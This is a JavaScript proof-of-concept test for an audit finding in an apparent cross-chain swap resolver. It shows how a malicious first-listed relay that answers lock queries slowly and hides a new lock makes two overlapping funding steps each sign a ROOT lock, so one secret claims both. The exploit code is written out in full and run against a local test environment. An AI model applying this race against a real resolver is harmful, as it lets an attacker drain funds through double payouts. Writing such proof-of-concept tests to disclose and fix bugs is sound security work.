// PoC (finding N2): BUY. r5's tick races each swap's step against stepTimeoutMs (60 s) and moves
// on; nothing stops the next tick from running the same swap while the first step is still running.
// handleBuy's funding step reads the user's incoming locks from apis[0] (the "prior" search, every
// page, every state) before it signs the ROOT lock. A user who runs the relay listed first answers
// the first step's pages slowly (each just under the 6 s request timeout), answers the next tick's
// step at once, and leaves the new lock out of the first step's last page. Both steps sign and send
// a ROOT lock, with consecutive nonces: two valid locks for one purchase, one secret opens both.
// Default stepTimeoutMs; the test takes about 2 min.
import { test } from "node:test";
import assert from "node:assert/strict";
import { randomBytes } from "node:crypto";
import { buySwap, relaySetup, sleep } from "./poc-lib.mjs";

test("BUY: a slow first relay makes two funding steps run at once; the resolver locks ROOT twice", { timeout: 300_000 }, async () => {
  const { env, liar } = await relaySetup({ liarFirst: true });
  try {
    const s = await buySwap(env);
    await env.evm.mine(2);
    // The first pagination (the first step) is answered slowly; any other one honestly at once.
    let slowNext = null; // the offset the first step asks for next
    liar.rule = async (route, body, json) => {
      if (route !== "/account/locks" || body.account_identifier?.address !== s.u.ice || body.state) return undefined;
      if (slowNext === null && body.offset === 0) slowNext = 0;
      if (body.offset !== slowNext) return undefined; // the second step: honest, at once
      if (body.offset < 1500) {
        await sleep(5_500); // under IceRootApi's 6 s timeout
        slowNext = body.offset + 100;
        const fake = Array.from({ length: 100 }, () => ({ lock_id: randomBytes(32).toString("hex"), sender: "tice1notyours", amount: "1" }));
        return { locks: fake, next_offset: slowNext };
      }
      slowNext = -1;
      // the last page of the first step: honest, minus the lock the second step just made
      return { ...json, locks: (json.locks ?? []).filter((l) => l.sender !== env.resolverIce), next_offset: null };
    };
    const first = env.resolver.tick(); // the funding step starts and hangs in the prior search
    await first; // tick gives up on it after stepTimeoutMs
    await env.resolver.tick(); // the same swap again: this step funds at once
    await sleep(30_000); // the first step finishes and funds too
    const mine = [...env.ice.state.locks.values()].filter((l) => l.sender === env.resolverIce && l.hash_lock === s.sec.hashLock);
    assert.equal(mine.length, 2, "two ROOT locks for one purchase");
    // the user claims both with the one secret
    for (const l of mine) env.ice.claimDirect(l.lock_id, s.sec.secret);
    assert.ok(mine.every((l) => l.state === "claimed"), "the user received the ROOT twice");
  } finally {
    await env.close();
  }
});
